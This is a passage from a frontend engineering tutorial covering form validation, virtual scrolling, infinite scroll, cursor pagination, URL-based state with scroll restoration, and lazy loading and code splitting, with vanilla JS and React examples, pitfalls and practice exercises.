  const res = await fetch('/api/signup', { method: 'POST', body: formData });
  if (res.status === 422) return { errors: (await res.json()).errors };
  if (!res.ok) return { errors: {}, message: 'Something went wrong. Your details are still here.' };
  return { errors: {}, message: 'Account created!' };
}

export function SignUpForm() {
  const [state, formAction, isPending] = useActionState(signUp, { errors: {} });
  return (
    <form action={formAction} noValidate>
      <label htmlFor="email">Email</label>
      <input id="email" name="email" type="email" required
             aria-invalid={!!state.errors.email} aria-describedby="email-error" />
      <p id="email-error">{state.errors.email}</p>

      <label htmlFor="password">Password</label>
      <input id="password" name="password" type="password" required
             aria-invalid={!!state.errors.password} aria-describedby="password-error" />
      <p id="password-error">{state.errors.password}</p>

      <button type="submit" disabled={isPending}>{isPending ? 'Creating…' : 'Create account'}</button>
      <p role="status">{state.message}</p>
    </form>
  );
}
```

One surprise: after a form Action completes, React **resets uncontrolled inputs** to their default values. That's great after success and bad after a validation error. To keep the values, return them in the state and use `defaultValue={state.values.email}`, or use controlled inputs. For large forms (dozens of fields, field arrays, schema validation), **React Hook Form with a zod schema** is the common choice ([06-react-guide.md §3.14](./06-react-guide.md#314-forms-with-react-hook-form--zod)), and sharing one zod schema between client and server keeps the rules in sync.

### Pitfalls

- **Validating on every keystroke from the start.** "Invalid email" appears after typing one letter. Validate on blur first, then on input.
- **Disabled submit buttons as the only feedback.** Users can't tell *why* the button is disabled, and disabled buttons aren't focusable, so screen reader users may not find it. Prefer an enabled button that shows the errors on click.
- **Errors only in color**, or only in a toast that disappears. Put the text next to the field and connect it with `aria-describedby`.
- **Regex email validation that's too strict.** It rejects real addresses (`+` aliases, new TLDs). `type="email"` plus a confirmation email is the real validation.
- **Trusting client validation.** Anyone can send any request with `curl`.
- **Clearing the form on error.** Users will not type it all again; they'll leave.
- **Blocking paste in password or confirmation fields.** It breaks password managers and makes accounts *less* secure.

### When not to use it

- **Heavy client validation for rules only the server knows** (stock levels, coupon validity). Ask the server once on submit instead of duplicating business logic in the browser.
- **Async checks for things that don't need them.** Checking "email already registered" on blur can leak which emails have accounts (account enumeration). For sensitive forms, check only on submit and give a neutral answer.
- **A form library for a two-field form.** Native constraints plus a few lines of JavaScript are enough.

### Practice

1. Build the sign-up form above with "validate on blur, then on input" behavior. Test it with only a keyboard and with a screen reader.
2. Add a debounced, cancelable "username available?" check against a fake API with random latency. Prove that typing fast never shows a stale answer.
3. Build an error summary: on submit, show a list of all errors at the top, each a link that focuses its field, and move focus to the summary.

Stuck? See the [hints and solutions for this topic](#s10-forms-at-scale-validation-and-async-checks).

---

## 11. Virtual scrolling (windowing)

### The problem

Render a list of 100,000 rows and the browser creates 100,000+ DOM nodes. Every node costs memory, style calculation and layout. The page takes seconds to appear, scrolling stutters, and typing in a filter box freezes.

But the user can only **see about 20 rows at a time.**

**Virtual scrolling** means: *render only the rows in (or near) the viewport, and fake the full height so the scrollbar still behaves as if every row exists.*

```text
┌──────────────────────┐ ← scroll container (fixed height, overflow: auto)
│ ┌──────────────────┐ │
│ │ spacer: 100,000 × │ │ ← one tall element gives the scrollbar its full size
│ │ 40px = 4,000,000px│ │
│ │                  │ │
│ │ row 5000 ◄────────┼─┼── only rows 4995–5025 actually exist in the DOM,
│ │ row 5001         │ │   absolutely positioned at index × rowHeight
│ │ ...              │ │
│ │ row 5025         │ │
│ └──────────────────┘ │
└──────────────────────┘
```

### How it works (fixed row height)

Given `scrollTop`, the container height and the row height:

```text
firstVisible = floor(scrollTop / rowHeight)
lastVisible  = ceil((scrollTop + containerHeight) / rowHeight)
```

Add a few extra rows above and below (**overscan**) so fast scrolling doesn't show blank gaps before the next render.

### Build it: vanilla JS

```html
<div id="list" style="height: 400px; border: 1px solid #ccc"></div>
<script>
function createVirtualList({ container, itemCount, itemHeight, renderItem, overscan = 5 }) {
  container.style.overflowY = 'auto';

  const spacer = document.createElement('div');
  spacer.style.position = 'relative';
  spacer.style.height = `${itemCount * itemHeight}px`;   // fake the full height
  container.append(spacer);

  function render() {
    const { scrollTop, clientHeight } = container;
    const start = Math.max(0, Math.floor(scrollTop / itemHeight) - overscan);
    const end = Math.min(itemCount, Math.ceil((scrollTop + clientHeight) / itemHeight) + overscan);

    const fragment = document.createDocumentFragment();
    for (let i = start; i < end; i++) {
      const row = renderItem(i);
      row.style.position = 'absolute';
      row.style.top = `${i * itemHeight}px`;
      row.style.height = `${itemHeight}px`;
      row.style.left = '0';
      row.style.right = '0';
      fragment.append(row);
    }
    spacer.replaceChildren(fragment);    // swap in only the visible rows
  }

  let ticking = false;
  container.addEventListener('scroll', () => {
    if (ticking) return;
    ticking = true;
    requestAnimationFrame(() => { render(); ticking = false; });   // at most once per frame
  }, { passive: true });

  render();
  return { refresh: render };
}

createVirtualList({
  container: document.getElementById('list'),
  itemCount: 100_000,
  itemHeight: 40,
  renderItem: i => {
    const div = document.createElement('div');
    div.textContent = `Row ${i + 1}`;
    div.dataset.row = String(i);          // handy for tests (topic 30)
    div.style.borderBottom = '1px solid #eee';
    div.style.padding = '10px';
    div.style.boxSizing = 'border-box';
    return div;
  },
});
</script>
```

Open DevTools → Elements while scrolling: there are only about 30 row elements at any moment, whatever the list length.

### Variable row heights (the hard part)

Real rows (chat messages, comments) have different heights. The approach:

1. **Estimate** every row's height at first (e.g. 60px).
2. **Measure** each row after it renders (with `ResizeObserver` or `getBoundingClientRect`) and store the real height.
3. Keep a **prefix-sum array** of offsets: `offsets[i]` = the top position of row `i` (the sum of all heights before it).
4. Find the first visible row with **binary search** on `offsets` (O(log n) instead of scanning every row).

```js
// offsets[i] = top of row i, in ascending order
function findStartIndex(offsets, scrollTop) {
  let lo = 0, hi = offsets.length - 1;
  while (lo < hi) {
    const mid = (lo + hi + 1) >> 1;
    if (offsets[mid] <= scrollTop) lo = mid;
    else hi = mid - 1;
  }
  return lo;   // the last row that starts at or above scrollTop
}

findStartIndex([0, 40, 100, 130, 200], 110);   // → 2 (row 2 starts at 100)
```

When a measured height differs from its estimate, every offset after it shifts, and the content can jump under the user's eyes. Libraries handle this by adjusting `scrollTop` to compensate. This complexity is why, in production, you usually use **TanStack Virtual** or **react-window**.

### React version (fixed height)

```tsx
import { useState, type ReactNode } from 'react';

type VirtualListProps<T> = {
  items: T[];
  itemHeight: number;
  height: number;
  getKey: (item: T) => string | number;
  renderItem: (item: T, index: number) => ReactNode;
  overscan?: number;
};

function VirtualList<T>({ items, itemHeight, height, getKey, renderItem, overscan = 5 }: VirtualListProps<T>) {
  const [scrollTop, setScrollTop] = useState(0);

  const start = Math.max(0, Math.floor(scrollTop / itemHeight) - overscan);
  const end = Math.min(items.length, Math.ceil((scrollTop + height) / itemHeight) + overscan);

  return (
    <div
      style={{ height, overflowY: 'auto' }}
      onScroll={e => setScrollTop(e.currentTarget.scrollTop)}
    >
      <div style={{ height: items.length * itemHeight, position: 'relative' }}>
        {items.slice(start, end).map((item, i) => {
          const index = start + i;
          return (
            <div
              key={getKey(item)}
              style={{ position: 'absolute', top: index * itemHeight, height: itemHeight, left: 0, right: 0 }}
            >
              {renderItem(item, index)}
            </div>
          );
        })}
      </div>
    </div>
  );
}
```

### React version: TanStack Virtual (production)

For variable heights, sticky headers, horizontal lists and grids, use a library. TanStack Virtual is "headless": it calculates which items to render and where; you render the markup.

```tsx
import { useRef } from 'react';
import { useVirtualizer } from '@tanstack/react-virtual';

type Message = { id: string; text: string };

function MessageList({ messages }: { messages: Message[] }) {
  const parentRef = useRef<HTMLDivElement>(null);

  const virtualizer = useVirtualizer({
    count: messages.length,
    getScrollElement: () => parentRef.current,
    estimateSize: () => 64,      // a guess; real heights are measured below
    overscan: 6,
  });

  return (
    <div ref={parentRef} style={{ height: 480, overflowY: 'auto' }}>
      <div style={{ height: virtualizer.getTotalSize(), position: 'relative' }}>
        {virtualizer.getVirtualItems().map(row => (
          <div
            key={row.key}
            data-index={row.index}                 // tells measureElement which row this is
            ref={virtualizer.measureElement}       // measures the real height after render
            style={{ position: 'absolute', top: 0, left: 0, right: 0, transform: `translateY(${row.start}px)` }}
          >
            {messages[row.index].text}
          </div>
        ))}
      </div>
    </div>
  );
}
```

Notice it does exactly what you built by hand: a spacer with the total size, absolutely positioned rows, an estimate plus measurement for variable heights. Reading the library's source after building your own is the fastest way to learn the remaining edge cases.

### Pitfalls

- **Ctrl+F doesn't find off-screen rows**, because they don't exist in the DOM. Provide your own search for very long lists.
- **Accessibility:** screen readers can't count rows that aren't there. Add `aria-rowcount` and `aria-rowindex` (tables) or `aria-setsize` and `aria-posinset` (lists).
- **Keeping state in rows.** A row's local state (an open menu, a half-typed input) is lost when it scrolls out and unmounts. Store that state above the list.
- **Giant lists and the maximum element height.** Browsers cap how tall an element can be, and the spacer silently stops growing at that cap. Measured limits are about **33.5 million px in Chrome and Safari** (just under 2²⁵) and about **17.9 million px in Firefox**. At 40 px per row that is roughly 840,000 rows in Chrome and Safari but only about 450,000 in Firefox, so a "1 million rows" demo can work in one browser and lose its last rows in another. These limits are implementation details, not part of any standard, so treat them as approximate. Beyond them, libraries scale the scroll position (map a shorter scrollbar onto the full range); for most products, the better answer is that nobody scrolls a million rows: add search and filters.
- **Calling `setState` on every scroll event** (as the simple React version does) re-renders the list on each event. It's acceptable for simple rows; for heavy rows, only update state when `start` or `end` actually changes.
- **Images changing row height after load** break fixed-height virtualization. Reserve space with fixed dimensions or `aspect-ratio`.
- **Virtualizing small lists.** Under a few hundred simple rows, the complexity isn't worth it. Try `content-visibility: auto` first ([topic 19](#19-css-performance)): one line of CSS that skips rendering of off-screen content.

### When not to use it

- **Lists under a few hundred rows.** Render them normally, or add `content-visibility: auto` ([topic 19](#19-css-performance)).
- **Content users search with Ctrl+F or print**, such as documentation or a legal document. Virtualization removes off-screen text from the page.
- **SEO-critical lists** rendered on the server. Crawlers and users without JavaScript should get real content; paginate instead ([topic 13](#13-pagination-offset-vs-cursor)).
- **When pagination is the better UX.** Users comparing items or returning to "the third page" are often better served by pages than by an endless virtual list.

### Practice

1. Render 50,000 rows without virtualization and record the time to render in DevTools → Performance. Then virtualize and compare.
2. Add overscan and scroll very fast. Find the smallest overscan with no visible gaps.
3. Build a variable-height version with estimates, measurement and binary search.
4. Implement "scroll to row 25,000" (hint: `container.scrollTop = offsets[25000]`).

Stuck? See the [hints and solutions for this topic](#s11-virtual-scrolling-windowing).

---

## 12. Infinite scroll

### The problem

You can't load 1 million feed items up front. Load a page of 20, and fetch more **as the user approaches the bottom**.

The old way was a scroll handler checking `scrollTop + clientHeight >= scrollHeight - 200` on every scroll event: it fires constantly and forces layout calculations. The modern way is **`IntersectionObserver`**.

### How it works

Place an empty **sentinel** element after the last item. An `IntersectionObserver` tells you, efficiently and asynchronously, when that sentinel comes within some distance of the viewport. That's your signal to load the next page.

The browser computes intersections itself, off your main-thread JavaScript, so there's no scroll handler and no forced layout.

### Build it

```html
<ul id="feed"></ul>
<div id="sentinel">Loading…</div>
<script>
const feed = document.getElementById('feed');
const sentinel = document.getElementById('sentinel');
let cursor = null;
let loading = false;
let done = false;

// fake API that returns pages of 20 items with a cursor
async function fetchPage(cursor) {
  await new Promise(r => setTimeout(r, 500));
  const start = cursor ?? 0;
  const items = Array.from({ length: 20 }, (_, i) => `Item ${start + i + 1}`);
  const nextCursor = start + 20 < 200 ? start + 20 : null;
  return { items, nextCursor };
}

async function loadMore() {
  if (loading || done) return;
  loading = true;
  sentinel.textContent = 'Loading…';
  let ok = false;
  try {
    const { items, nextCursor } = await fetchPage(cursor);
    feed.append(...items.map(text => Object.assign(document.createElement('li'), { textContent: text })));
    cursor = nextCursor;
    done = nextCursor === null;
    ok = true;
    if (done) {
      observer.disconnect();
      sentinel.textContent = 'You reached the end.';
    }
  } catch {
    // Don't retry automatically in a loop: show a button. ("Scroll to retry" wouldn't work either,
    // because the sentinel never leaves the viewport, so the observer never fires again.)
    const retryButton = Object.assign(document.createElement('button'), { type: 'button', textContent: 'Retry' });
    retryButton.addEventListener('click', loadMore);
    sentinel.replaceChildren('Failed to load. ', retryButton);
  } finally {
    loading = false;
  }
  // If the page still isn't full, the sentinel is still visible and the observer
  // won't fire again (it only fires on CHANGES), so check again ourselves. Only after a success:
  // re-checking after a failure would hammer a failing server in a tight loop.
  if (ok && !done && sentinel.getBoundingClientRect().top < innerHeight + 400) loadMore();
}

const observer = new IntersectionObserver(entries => {
  if (entries[0].isIntersecting) loadMore();
}, { rootMargin: '400px' });   // start loading 400px BEFORE the sentinel is visible

observer.observe(sentinel);
</script>
```

### React version

The observer belongs in an effect, and a **callback ref** is the cleanest way to attach it to whichever element is the sentinel. Keep the latest `onLoadMore` in a ref so the observer doesn't need to be recreated on every render. The full hook is in the [solutions](#s12-infinite-scroll); TanStack Query's `useInfiniteQuery` manages the pages, cursors and loading flags for you.

### Pitfalls

- **The observer only fires on changes.** If one page doesn't fill the screen, the sentinel stays visible and no new event fires. The re-check at the end of `loadMore` handles this.
- **Retry loops.** A "load again if the sentinel is still visible" check that also runs after a *failure* sends requests in a tight loop to a server that is already failing. Only re-check after success, and show a Retry button on error.
- **Double loading.** Without the `loading` flag, several intersection events can trigger the same page twice.
- **Unbounded DOM.** After 5,000 items, the page slows down again. Combine infinite scroll with **virtualization** ([topic 11](#11-virtual-scrolling-windowing)).
- **Lost position on Back.** The user clicks an item, presses Back, and lands at the top of page 1. Store the loaded pages and scroll position and restore them ([topic 14](#14-url-as-state-deep-links-filters-and-scroll-restoration) shows how).
- **An unreachable footer.** If the page footer has important links, infinite scroll makes it impossible to reach. Consider a "Load more" button instead.
- **Accessibility:** announce new content ("20 more items loaded") with a live region ([topic 29](#29-accessibility-for-interactive-components)), and give keyboard users a way to load more.

### When not to use it

- **Goal-oriented browsing** (search results, product catalogs where users compare, admin tables). Users want to know "how many", jump to a page, and come back to the same place. Use pagination or "Load more".
- **Pages with a useful footer** (contact, legal, sitemap links).
- **When users need to share or bookmark a position.** "Page 7" is a URL; "about 140 items down an infinite feed" isn't.

A **"Load more" button** is often the best compromise: the user stays in control, the footer is reachable, keyboard and screen reader users get an obvious control, and you can still auto-load after the first manual click.

### Practice

1. Build the feed above, then throttle the network in DevTools and check that nothing loads twice.
2. Add an error state with a "Retry" button.
3. Restore the scroll position and loaded items when navigating back.
4. Build a React `useInfiniteScroll(callback)` hook that returns a `ref` for the sentinel.

Stuck? See the [hints and solutions for this topic](#s12-infinite-scroll).

---

## 13. Pagination: offset vs cursor

### The problem

Every list API pages its results. How you page determines whether users see **duplicates or missing items** when the data changes while they browse.

### How it works: the two approaches

**Offset pagination:** "skip N, take 20".

```text
GET /posts?offset=40&limit=20
```

**Cursor pagination:** "give me 20 items after this specific item".

```text
GET /posts?after=post_8f3a&limit=20
→ { items: [...], nextCursor: "post_91bc" }
```

### Why offset pagination breaks

```text
Page 1 loaded: posts 1–20
Someone publishes a new post at the top.
Page 2 request: offset=20 → the old post 20 is now at position 21,
                so post 20 appears AGAIN at the top of page 2 (duplicate).
If a post is deleted instead, one post is SKIPPED.
```

A cursor points at a specific item, so new items at the top don't shift what comes "after" it.

| | Offset | Cursor |
|---|---|---|
| Jump to page 37 | ✅ Easy | ❌ Not possible directly |
| Stable when data changes | ❌ Duplicates or gaps | ✅ Stable |
| Database performance on deep pages | ❌ Slow (the database still scans skipped rows) | ✅ Fast (uses an index) |
| Best for | Admin tables, search results with page numbers | Feeds, infinite scroll, chat history |

### Build it: a cursor-paginated list with client-side deduplication

The client side of cursor pagination is small, but three details matter: treat the cursor as opaque, stop when there is no next cursor, and deduplicate by ID in case the server (or a retry) returns an item twice.

```js
function createCursorList(fetchPage) {
  const items = [];
  const seen = new Set();
  let cursor = null;
  let hasMore = true;

  async function loadNext() {
    if (!hasMore) return [];
    const page = await fetchPage(cursor);          // { items, nextCursor }
    const fresh = page.items.filter(item => !seen.has(item.id));
    fresh.forEach(item => seen.add(item.id));
    items.push(...fresh);
    cursor = page.nextCursor;                      // opaque string: never parse or build it yourself
    hasMore = page.nextCursor != null;
    return fresh;
  }

  return { loadNext, get items() { return items; }, get hasMore() { return hasMore; } };
}
```

**How the server builds a stable cursor (keyset pagination).** Sorting by `createdAt` alone isn't enough, because two posts can share a timestamp, and then items get skipped or repeated at page boundaries. The cursor encodes the **sort key plus a unique tiebreaker**, and the query asks for rows strictly "after" that pair:

```text
SELECT * FROM posts
WHERE (created_at, id) < (:cursorCreatedAt, :cursorId)
ORDER BY created_at DESC, id DESC
LIMIT 20
```

You won't write that SQL as a frontend engineer, but knowing it lets you spot a broken API ("why do I sometimes see the same post twice?") and ask for the right fix.

### Pitfalls

- **Using offset pagination for infinite scroll feeds** produces the duplicate bug above. Deduplicate items by ID on the client as a safety net either way.
- **Exposing raw database IDs as cursors.** Servers often encode the cursor (e.g. base64 of `{createdAt, id}`). Treat it as an opaque string: never parse or construct it on the client.
- **Not putting the page in the URL.** `?page=3` should survive a refresh and be shareable ([topic 14](#14-url-as-state-deep-links-filters-and-scroll-restoration)).
- **Showing a total count you can't afford.** `COUNT(*)` over millions of filtered rows is slow. Many APIs return "about 12,000 results" or just "has more"; design the UI for that.

### When not to use it

- **Cursor pagination when users need page numbers** ("go to page 37", "showing 721–740 of 12,000") and the data is stable, such as an admin table sorted by name. Offset is simpler and fine there.
- **Any pagination for small datasets.** If the whole list is 300 rows, send it once and paginate, sort and filter on the client.

### Practice

1. Simulate the duplicate bug: page through an array with offsets while inserting items at the front.
2. Fix it with cursors: return items after a given ID.
3. Build a table with page numbers synced to `?page=` in the URL.

Stuck? See the [hints and solutions for this topic](#s13-pagination-offset-vs-cursor).

---

## 14. URL as state: deep links, filters and scroll restoration

### The problem

A user filters a product list to "running shoes, size 42, under €100, sorted by price", scrolls down, opens a product, and presses **Back**. They land on an unfiltered list at the top. Or they send the filtered list to a friend, and the friend sees the default page. Or they press **Refresh** and lose everything.

All of these are the same bug: **state that belongs in the URL was kept only in memory.**

The URL is the one piece of state that survives refresh, Back and Forward, bookmarks, sharing, opening in a new tab, and even analytics. A strong frontend engineer treats it as a first-class state store.

### How it works

**What belongs in the URL?** Ask: "If I sent this link to a colleague, should they see the same thing?"

| Put in the URL | Keep out of the URL |
|---|---|
| Current page/route, selected item ID | Half-typed form input |
| Search query, filters, sort order, page number | Whether a dropdown is open |
| Active tab, which modal/detail panel is open (if linkable) | Hover state, scroll position (handled separately) |
| Map viewport, date range on a dashboard | Secrets, tokens, personal data (URLs end up in logs and `Referer` headers) |

**The tools:**
- `URL` and `URLSearchParams` parse and build query strings safely (they handle encoding for you).
- `history.pushState(state, '', url)` changes the URL and **adds** a history entry (use for meaningful navigation: a new search, a new page).
- `history.replaceState(state, '', url)` changes the URL **without** adding an entry (use for refinements such as each keystroke in a search box, so Back doesn't step through every letter).
- The `popstate` event fires when the user presses Back or Forward. Neither `pushState` nor `replaceState` fire it.
- The **Navigation API** (`navigation.navigate()`, the `navigate` event) is a modern, single-event replacement for all of this, Baseline since January 2026. Use the History API when you must support older browsers; routers hide the difference.

**The golden rule:** make the URL the **single source of truth**. Don't keep `filters` in a variable *and* in the URL and try to sync them both ways. Read the state from the URL, render from it, and change it by changing the URL.

### Build it: a tiny URL-state store

```js
// Read and write typed state in the query string, with defaults kept out of the URL.
function createUrlState(defaults) {
  const listeners = new Set();

  function read() {
    const params = new URL(location.href).searchParams;
    const state = { ...defaults };
    for (const key of Object.keys(defaults)) {
      const raw = params.get(key);
      if (raw === null) continue;
      state[key] = typeof defaults[key] === 'number' ? Number(raw) || defaults[key] : raw;   // "abc" → default
      // The URL is user input: also check ranges and allowed values (page ≥ 1, a known sort) where you use them.
    }
    return state;
  }

  function write(patch, { replace = false } = {}) {
    const next = { ...read(), ...patch };
    const url = new URL(location.href);
    for (const [key, value] of Object.entries(next)) {
      if (value === defaults[key] || value === '') url.searchParams.delete(key);   // short, clean URLs
      else url.searchParams.set(key, String(value));
    }
    history[replace ? 'replaceState' : 'pushState'](history.state, '', url);
    listeners.forEach(fn => fn(next));
  }

  window.addEventListener('popstate', () => listeners.forEach(fn => fn(read())));   // Back / Forward

  return { read, write, subscribe(fn) { listeners.add(fn); return () => listeners.delete(fn); } };
}

// usage
const filters = createUrlState({ q: '', sort: 'relevance', page: 1 });
filters.subscribe(state => renderProducts(state));       // render from the URL, always
renderProducts(filters.read());                           // initial render, e.g. from a shared link

searchInput.addEventListener('input', () =>
  filters.write({ q: searchInput.value, page: 1 }, { replace: true }));   // typing: don't flood history
sortSelect.addEventListener('change', () =>
  filters.write({ sort: sortSelect.value, page: 1 }));                    // a real choice: new entry
```

Note `page: 1` on every filter change: a new filter with an old page number is a classic bug ("page 7 of 2").

### Build it: scroll restoration

Browsers restore scroll position on Back for normal page loads. In a single-page app, they try (`history.scrollRestoration = 'auto'` is the default), but they restore **before** your data has loaded, so the page is too short and the position is lost. The fix is to take control:

```js
history.scrollRestoration = 'manual';   // we'll do it ourselves

// Save the position into the current history entry before leaving it.
// Debounce it (topic 1): browsers rate-limit the History API. Safari throws a SecurityError after
// about 100 calls in a short window, so saving on every scroll event, or even every frame, breaks.
function saveScroll() {
  history.replaceState({ ...history.state, scrollY: window.scrollY }, '');
}
window.addEventListener('scroll', debounce(saveScroll, 150), { passive: true });   // once, when scrolling pauses

// After rendering the data for a history entry, restore its position.
async function onNavigate() {
  await renderRouteData();                           // wait until the content exists
  const y = history.state?.scrollY ?? 0;
  window.scrollTo(0, y);
}
window.addEventListener('popstate', onNavigate);
```

For an infinite list ([topic 12](#12-infinite-scroll)), restoring `scrollY` isn't enough: you also need the **pages that were loaded**. Keep them in a cache keyed by the URL (TanStack Query does this) so that Back renders all loaded pages instantly and the scroll position becomes valid again.

### React version

Routers give you this out of the box. In React Router (see [06-react-guide.md §3.12](./06-react-guide.md#312-routing-react-router)), `useSearchParams` reads and writes the query string, and the `<ScrollRestoration />` component handles scroll positions:

```tsx
import { useSearchParams } from 'react-router';

export function ProductFilters() {
  const [params, setParams] = useSearchParams();
  const q = params.get('q') ?? '';
  const sort = params.get('sort') ?? 'relevance';

  function update(patch: Record<string, string>, replace = false) {
    setParams(prev => {
      const next = new URLSearchParams(prev);
      for (const [key, value] of Object.entries(patch)) {
        if (value) next.set(key, value); else next.delete(key);
      }
      next.delete('page');                    // any filter change resets pagination
      return next;
    }, { replace });
  }

  return (
    <>
      <input value={q} onChange={e => update({ q: e.target.value }, true)} aria-label="Search products" />
      <select value={sort} onChange={e => update({ sort: e.target.value })} aria-label="Sort by">
        <option value="relevance">Relevance</option>
        <option value="price-asc">Price: low to high</option>
      </select>
    </>
  );
}
```

There is no `useState` for `q` or `sort`: the URL **is** the state. Combine it with a debounced value ([topic 1](#1-debounce)) before fetching. For larger apps, libraries such as `nuqs` add typed, validated search-param state on top of this.

### Pitfalls

- **Two sources of truth.** Keeping filters in component state and "syncing" to the URL in an effect creates loops and Back-button bugs. Derive from the URL.
- **`pushState` on every keystroke.** Back then steps through "r", "re", "rea"… Use `replaceState` for refinements.
- **Calling the History API at high frequency.** Browsers rate-limit `pushState` and `replaceState` to stop pages from flooding the history. Safari throws a `SecurityError` after about 100 calls in a short window (its message says "more than 100 times per 30 seconds" in most versions), and other browsers throw or silently ignore the extra calls. Writing on every scroll event, animation frame or slider movement will hit this; debounce the write or wait for the interaction to end.
- **Not validating URL input.** The query string is user input. `?page=-5`, `?sort=<script>` or `?page=abc` must fall back to defaults, and values must never be inserted as HTML ([topic 42](#42-frontend-security-essentials)).
- **Putting sensitive data in URLs.** URLs are logged by servers and proxies, stored in history, and sent in the `Referer` header.
- **Huge URLs.** Serializing a whole state object (selected IDs of 500 rows) produces URLs that break in emails and hit server limits. Store big state elsewhere and put an ID in the URL.
- **Restoring scroll before content exists.** Always restore *after* the data for that entry has rendered.
- **Forgetting the server.** A deep link like `/products?q=shoes` must work on a fresh page load, which means the server (or static host) must serve the app for every route and the app must read the URL on startup.

### When not to use it

- **Ephemeral UI state** (an open dropdown, a hover preview). Putting it in the URL clutters history and makes Back feel broken.
- **State that's private or personal.** Draft messages, unsaved form data: use memory or storage ([topic 27](#27-browser-storage-and-cross-tab-sync)).
- **High-frequency state** such as a slider being dragged or a map being panned. Update the URL when the interaction **ends**, not 60 times a second.

### Practice

1. Build a product list with search, sort and page stored in the URL. Refresh, use Back/Forward, and open the link in a new tab: the view must be identical each time.
2. Make typing in the search box use `replaceState` and choosing a sort use `pushState`. Check the history behavior with the Back button.
3. Implement manual scroll restoration for a list whose data loads asynchronously, then extend it to an infinite list that restores all loaded pages.

Stuck? See the [hints and solutions for this topic](#s14-url-as-state-deep-links-filters-and-scroll-restoration).

---

## 15. Lazy loading and code splitting

### The problem

Your app ships one 2 MB JavaScript bundle. The login page needs 50 KB of it, but users download, parse and execute all 2 MB before seeing anything. Images far down the page download before the ones at the top.

**Lazy loading** means: *load things when they're needed, not before.*

### How it works

Lazy loading moves work from "page load" to "when it's needed". The browser does it for images and iframes with one attribute; for JavaScript, your bundler does it when it sees a dynamic `import()`: that module and its dependencies go into a separate file (a **chunk**) that is downloaded only when the `import()` runs. The art is choosing **where** to split: at route boundaries and around heavy, rarely used features.

### Build it: images and iframes need one attribute

```html
<img src="product.jpg" alt="Blue running shoe" width="600" height="400" loading="lazy">
<iframe src="https://example.com/map" title="Store location map" loading="lazy"></iframe>
```

The browser delays loading until the element is near the viewport. Always set `width` and `height` (or CSS `aspect-ratio`) so the layout doesn't jump when the image arrives ([CLS in topic 20](#20-core-web-vitals-measuring-what-users-feel)).

> **Never lazy-load the main image at the top of the page** (the "hero" image). It's usually the LCP element, and lazy loading it makes the page *slower*. Give it `fetchpriority="high"` instead.

### Build it: code splitting with dynamic `import()`

A static `import` puts the module in the main bundle. A **dynamic `import()`** tells the bundler (Vite, webpack) to create a **separate file**, loaded only when that line runs:

```js
button.addEventListener('click', async () => {
  const { openChartEditor } = await import('./chart-editor.js');   // downloaded on first click
  openChartEditor();
});
```

### Build it: recovering from chunk-load failures after a deploy

A user opens your app at 9:00. You deploy at 9:30, and the old chunk files are deleted. At 9:45 they click "Settings", the browser requests `SettingsPage.3f9a2c.js`, and gets a 404. Without handling, the page silently breaks. Vite fires a `vite:preloadError` event on `window` when a dynamic import fails, which is the right place for a one-time reload:

```js
window.addEventListener('vite:preloadError', (event) => {
  // Reload to pick up the new HTML (and new chunk names), but at most once a minute:
  // that prevents a reload loop if the chunk is really gone, and still recovers after the NEXT deploy.
  const key = 'reloaded-after-chunk-error';
  const lastReload = Number(sessionStorage.getItem(key) ?? 0);
  if (Date.now() - lastReload > 60_000) {
    sessionStorage.setItem(key, String(Date.now()));
    event.preventDefault();          // stop the error from being thrown
    location.reload();
  }
});
```

For other bundlers, wrap the import yourself: `import('./x.js').catch(() => { /* same guarded-reload logic */ })`. A reload throws away anything the user was typing, so if the page may hold unsaved work, show a "A new version is available. Reload" prompt instead of reloading automatically. Two server-side habits prevent most of these errors: serve HTML with `Cache-Control: no-cache` so users get new chunk names quickly ([topic 21](#21-loading-performance-resource-hints-images-and-http-caching)), and keep the previous deploy's assets online for a while.

### React version: `lazy` and `Suspense`

```tsx
import { lazy, Suspense } from 'react';

const SettingsPage = lazy(() => import('./SettingsPage'));   // separate chunk

function App() {
  return (
    <Suspense fallback={<p>Loading settings…</p>}>
      <SettingsPage />
    </Suspense>
  );
}
```

**Split by route first.** Each page becomes its own chunk, which is the biggest win for the least effort. Then split heavy, rarely used components: chart libraries, rich text editors, maps, PDF viewers.

### Preloading the split code

Waiting until the click to start downloading adds delay. Start the download on **intent**:

```js
const loadEditor = () => import('./chart-editor.js');
button.addEventListener('pointerenter', loadEditor, { once: true });   // hover → start downloading
button.addEventListener('click', async () => (await loadEditor()).openChartEditor());
```

Module imports are cached, so the second `import()` call reuses the first download.

### Pitfalls

- **Splitting too finely.** 200 tiny chunks mean 200 requests and waterfalls. Split at meaningful boundaries.
- **Lazy-loading what's needed immediately**, such as the hero image or the first screen's components, makes the page slower.
- **Chunk load failures after a deploy.** Users with an old tab open request chunk files that no longer exist. Handle them as shown above, and wrap lazy routes in an error boundary ([topic 9](#9-loading-empty-and-error-states)) so a failure shows "Reload to update" instead of a blank page.
- **Layout shift from late content.** Reserve space for lazy content with fixed dimensions or skeletons.

### When not to use it

- **Above-the-fold content**: the hero image, the first screen's components, critical CSS.
- **Small modules.** Splitting out a 3 KB component costs an extra request and a loading state for no benefit.
- **Things the user is about to need anyway.** If 90% of users open the editor right after the page loads, lazy loading it just delays them. Load it eagerly, or prefetch it right after load ([topic 22](#22-prefetching-on-intent-and-perceived-speed)).

### Practice

1. Run a production build and open the bundle analyzer (`rollup-plugin-visualizer` for Vite). Find your three largest dependencies ([topic 23](#23-bundle-size-tree-shaking-and-performance-budgets) goes deeper).
2. Split a heavy component with `lazy`, and confirm in the Network tab that its chunk loads only when needed.
3. Add hover-preloading and measure the difference in click-to-render time.

Stuck? See the [hints and solutions for this topic](#s15-lazy-loading-and-code-splitting).

---

# Tier 2: Important

---

## 16. The rendering pipeline and layout thrashing

### The problem

You need to know how the browser turns your HTML, CSS and JavaScript into pixels. Without that, performance work is guesswork. With it, you can predict which code will be slow before you measure it.

### How it works: the pipeline

```text
JavaScript → Style → Layout → Paint → Composite
   │           │        │        │         │
 change      which    where is  fill in   combine layers
 the DOM     CSS      every     pixels    on the GPU and
 or styles   rules    box, how  (text,    show the frame
             apply?   big?      colors)
```

| Step | Also called | Triggered by changing |
|---|---|---|
| **Style** | Recalculate style | Classes, inline styles, DOM structure |
| **Layout** | Reflow | Size or position: `width`, `height`, `top`, `margin`, font size, adding or removing elements, text content |
| **Paint** | Repaint | Appearance only: `color`, `background`, `box-shadow`, `visibility` |
| **Composite** | | `transform`, `opacity` (on their own layer): **skips layout and paint** |

